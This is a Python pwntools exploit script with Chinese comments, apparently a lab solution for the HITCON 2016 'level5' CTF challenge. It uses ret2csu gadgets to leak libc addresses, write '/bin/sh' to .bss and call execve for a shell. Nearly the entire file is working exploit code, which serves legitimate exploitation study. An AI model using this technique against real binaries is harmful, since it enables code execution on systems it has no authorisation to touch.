#!/usr/bin/env python3
# 实验 2A 第二部分：CTF-wiki 中级 ROP —— ret2csu
# 题目：HITCON 2016 Quals level5（64 位，Partial RELRO，No canary，NX，No PIE）
#
# 漏洞：vulnerable_function() 把 0x200 字节读入 0x80 字节的栈缓冲区，栈溢出。
# 程序里没有 system()，也没有 "/bin/sh"，NX 开启；64 位程序传参用寄存器 rdi/rsi/rdx，
# 而程序自身没有直接控制这三个寄存器的片段，只有 __libc_csu_init 末尾的两段代码可用：
#   0x40061a: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
#   0x400600: mov rdx, r13; mov rsi, r14; mov edi, r15d; call qword ptr [r12 + rbx*8]
# 利用它们三次劫持控制流：
#   ① write(1, write@got, 0x18)  泄露 write / read / __libc_start_main 三个函数的地址，得到 libc
#   ② read(0, bss, 16)           把 execve 的地址和 "/bin/sh" 写进 .bss
#   ③ 调用 [bss] 即 execve，参数 (bss+8, 0, 0)，即 execve("/bin/sh", NULL, NULL)
#
# 用法：
#   python exp.py              用题目自带的 libc.so.6（Ubuntu 16.04 的 glibc 2.23）运行，
#                              由 ld-2.23.so 加载；execve 的偏移直接取自 libc.so.6 文件，不需要联网
#   python exp.py --identify   同样用题目自带的 libc 运行，但不读取 libc 文件，只根据泄露出来的地址
#                              确定 libc 版本（LibcSearcher，调用 libc.rip 的在线接口，需要联网）
#   python exp.py --local      直接用本机的 libc 运行（与 ctf-wiki 的做法一致），偏移取自本机 libc 文件
import sys

from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

elf = ELF('./level5', checksec=False)
csu_end_addr = 0x40061A      # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
csu_front_addr = 0x400600    # mov rdx, r13 ; mov rsi, r14 ; mov edi, r15d ; call [r12 + rbx*8]
write_got = elf.got['write']
read_got = elf.got['read']
lsm_got = elf.got['__libc_start_main']
main_addr = elf.symbols['main']
bss_base = elf.bss()

mode = 'identify' if '--identify' in sys.argv else 'local' if '--local' in sys.argv else 'file'
if mode == 'local':
    sh = process('./level5')
    libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
else:
    sh = process(['./ld-2.23.so', '--library-path', '.', './level5'])
    libc = None if mode == 'identify' else ELF('./libc.so.6', checksec=False)


def csu(rbx, rbp, r12, r13, r14, r15, ret_to, pad_to=None):
    """借助 __libc_csu_init 的两段代码，以 edi=r15d、rsi=r14、rdx=r13 为参数调用 [r12+rbx*8]，
       调用结束后回到 ret_to。rbx=0、rbp=1 使调用后的循环判断 (rbx+1 == rbp) 成立，只调用一次。"""
    payload = b'a' * 0x80 + b'b' * 8                  # 填满 buf 和保存的 rbp
    payload += p64(csu_end_addr)
    payload += flat(rbx, rbp, r12, r13, r14, r15)     # 依次弹入 rbx rbp r12 r13 r14 r15
    payload += p64(csu_front_addr)
    payload += b'a' * 0x38        # call 返回后: add rsp,8; pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15
    payload += p64(ret_to)
    if pad_to is not None:
        # 把输入补到 read 的长度上限 0x200，这样后面紧跟着发送的数据不会被这次 read 一并读走
        assert len(payload) <= pad_to
        payload = payload.ljust(pad_to, b'\x00')
    sh.send(payload)


# ---------- 第 ① 步：泄露 libc ----------
sh.recvuntil(b'Hello, World\n')
csu(0, 1, write_got, 0x18, write_got, 1, main_addr)   # write(1, write_got, 0x18)
leak = sh.recvn(0x18)
write_addr, read_addr, lsm_addr = [u64(leak[i:i + 8]) for i in range(0, 0x18, 8)]
log.success('write @ %#x', write_addr)
log.success('read  @ %#x', read_addr)
log.success('__libc_start_main @ %#x', lsm_addr)

if libc is not None:
    # 已有 libc 文件：直接用文件里的偏移
    libc_base = write_addr - libc.symbols['write']
    execve_addr = libc_base + libc.symbols['execve']
    log.info('使用 libc 文件: %s', libc.path)
else:
    # 没有 libc 文件：拿泄露的地址去 libc.rip 查询（LibcSearcher）。
    # 匹配只看地址的低 12 位（页内偏移），不受 ASLR 影响。
    #   只用 write 一个符号：接口返回 10 个候选，其中并不包含实际使用的版本；
    #   加上 read：还剩 2 个；再加上 __libc_start_main：唯一。
    from LibcSearcher import LibcSearcher
    searcher = LibcSearcher('write', write_addr)
    log.info('只用 write:           %d 个候选: %s', len(searcher), sorted(searcher))
    searcher.add_condition('read', read_addr)
    log.info('加 read:              %d 个候选: %s', len(searcher), sorted(searcher))
    searcher.add_condition('__libc_start_main', lsm_addr)
    candidates = sorted(searcher)
    log.info('加 __libc_start_main: %d 个候选: %s', len(candidates), candidates)
    assert len(candidates) == 1, '无法唯一确定 libc 版本'
    libc_base = write_addr - searcher.dump('write')
    execve_addr = libc_base + searcher.dump('execve')
    log.success('libc: %s', candidates[0])

log.success('libc base @ %#x', libc_base)
log.success('execve   @ %#x', execve_addr)

# ---------- 第 ② 步：把 execve 地址和 "/bin/sh" 写进 .bss ----------
sh.recvuntil(b'Hello, World\n')
csu(0, 1, read_got, 16, bss_base, 0, main_addr, pad_to=0x200)   # read(0, bss_base, 16)
sh.send(p64(execve_addr) + b'/bin/sh\x00')

# ---------- 第 ③ 步：execve("/bin/sh", NULL, NULL) ----------
sh.recvuntil(b'Hello, World\n')
csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)   # 调用 [bss_base]，参数 (bss_base+8, 0, 0)

sh.interactive()
